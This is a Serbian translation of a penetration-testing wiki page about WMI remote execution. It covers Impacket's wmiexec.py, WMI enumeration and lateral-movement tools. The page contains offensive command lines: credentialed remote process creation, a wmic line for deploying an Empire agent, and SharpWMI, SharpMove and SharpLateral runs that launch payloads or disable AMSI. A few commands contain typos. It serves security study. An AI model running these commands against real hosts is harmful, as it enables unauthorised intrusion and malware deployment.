# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>Objašnjenje načina rada

Procesi se mogu pokretati na hostovima kada su poznati korisničko ime i lozinka ili hash, korišćenjem WMI-ja. Wmiexec izvršava komande pomoću WMI-ja, pružajući iskustvo poluinteraktivne ljuske.

**dcomexec.py:** Korišćenjem različitih DCOM krajnjih tačaka, ova skripta pruža poluinteraktivnu ljusku sličnu onoj koju pruža `wmiexec.py`. Izabrana vrednost `-object` određuje krajnju tačku; podržani objekti uključuju `MMC20.Application`, `ShellWindows` i `ShellBrowserWindow`, pri čemu poslednji pruža tehniku Shell Browser Window istaknutu u originalnom vodiču.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Preuzimanje WMI izlaza pomoću Impacket-a

`wmiexec.py` poziva `Win32_Process.Create` preko DCOM/WMI-ja, koristeći dostavljeni administratorski nalog. Podrazumevano, preusmerava stdout i stderr u privremenu datoteku čiji naziv počinje sa `__`, a zatim sledi vremenska oznaka, u ciljnom deljenom resursu `ADMIN$`, čita je preko SMB-a, pa je briše. Zato je za preuzimanje izlaza potreban DCOM pristup, kao i deljeni resurs u koji udaljeni proces može da upisuje i koji može da se čita preko SMB-a. Opcija `-share` bira drugi deljeni resurs za izlaz; `-nooutput` izvršava komande bez uspostavljanja SMB veze ili preuzimanja izlaza.<sup>[[4]](#references)</sup>

Uočena datoteka `__` u `ADMIN$` zato može biti privremeni artefakt rezultata komande, a ne pripremljena izvršna datoteka.<sup>[[4]](#references)[[5]](#references)</sup> U opisanom slučaju zasebno su korišćene [vrednosti Windows Registry-ja za pripremu i vraćanje podataka](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return) za komande pokrenute preko DCOM/CIM-a; to nije podrazumevani SMB put za izlaz u `wmiexec.py`-ju.<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>Osnove WMI-ja

### <span class="translation-source-anchor" id="namespace"></span>Prostor imena

Organizovan u hijerarhiji nalik direktorijumima, WMI-jev kontejner najvišeg nivoa je \root, ispod kojeg su organizovani dodatni direktorijumi, koji se nazivaju prostori imena.<sup>[[1]](#references)</sup>
Komande za izlistavanje prostora imena:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

Klase unutar imenskog prostora mogu se izlistati pomoću:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**Klase**

Poznavanje naziva WMI klase, kao što je win32_process, i prostora imena u kojem se nalazi ključno je za svaku WMI operaciju.
Komande za izlistavanje klasa koje počinju sa `win32`:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

Pozivanje klase:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>Metode

Metode, koje predstavljaju jednu ili više izvršnih funkcija WMI klasa, mogu se izvršavati.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>WMI enumeracija

### <span class="translation-source-anchor" id="wmi-service-status"></span>Status WMI servisa

Komande za proveru da li je WMI servis operativan:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>Informacije o sistemu i procesima

Prikupljanje informacija o sistemu i procesima putem WMI-ja:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

Za napadače, WMI je moćan alat za enumerisanje osetljivih podataka o sistemima ili domenima.<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

Daljinsko ispitivanje WMI-ja radi dobijanja određenih informacija, kao što su lokalni administratori ili prijavljeni korisnici, moguće je uz pažljivo sastavljanje komandi.

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**Ručno daljinsko ispitivanje WMI-ja**

Diskretno utvrđivanje lokalnih administratora na udaljenom računaru i prijavljenih korisnika može se obaviti pomoću određenih WMI upita. `wmic` takođe podržava čitanje iz tekstualne datoteke radi istovremenog izvršavanja komandi na više čvorova.<sup>[[1]](#references)</sup>

Za daljinsko izvršavanje procesa preko WMI-ja, kao što je postavljanje Empire agenta, koristi se sledeća struktura komande, pri čemu vrednost povratnog koda „0“ označava uspešno izvršavanje:<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

Ovaj proces ilustruje mogućnosti WMI-ja za udaljeno izvršavanje i enumeraciju sistema, ističući njegovu korisnost i za administraciju sistema i za testiranje penetracije.

## <span class="translation-source-anchor" id="automatic-tools"></span>Automatski alati

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- Možete koristiti i **Impacket-ov `wmiexec`**.


## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Korišćenje akreditiva za preuzimanje kontrole nad Windows računarima – 3. deo (WMI i WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket – dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Vodič za početnike kroz Impacket Tool Kit, 1. deo – Hacking Articles (Internet Archive)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket – wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender – 3AM napada evropske škole](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
